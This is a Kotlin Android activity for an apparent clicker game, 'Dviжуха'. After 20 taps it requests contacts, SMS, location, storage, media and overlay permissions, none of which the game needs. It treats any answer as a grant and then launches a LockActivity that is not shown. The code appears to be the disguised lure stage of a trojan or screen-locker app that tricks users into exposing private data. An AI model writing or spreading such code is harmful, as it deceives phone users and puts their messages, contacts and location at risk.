package com.example.dvizhuha

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class ClickerActivity : AppCompatActivity() {
    private var clicks = 0
    private val requiredClicks = 20
    private var permissionsGranted = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }
        val title = TextView(this).apply {
            text = "Dviжуха\nНажми 20 раз, чтобы начать"
            textSize = 24f
        }
        val counter = TextView(this).apply { text = "Кликов: 0 / $requiredClicks" }
        val button = Button(this).apply { text = "КЛИК" }

        button.setOnClickListener {
            clicks++
            counter.text = "Кликов: $clicks / $requiredClicks"
            if (clicks >= requiredClicks) {
                if (permissionsGranted) {
                    launchLock()
                } else {
                    requestAllPermissions()
                }
            }
        }
        layout.addView(title); layout.addView(counter); layout.addView(button)
        setContentView(layout)
    }

    private fun requestAllPermissions() {
        val perms = mutableListOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.SYSTEM_ALERT_WINDOW
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.READ_MEDIA_IMAGES)
        val need = perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 100)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) {
            permissionsGranted = true
            launchLock()
        }
    }

    private fun launchLock() {
        startActivity(Intent(this, LockActivity::class.java))
        finish()
    }
}
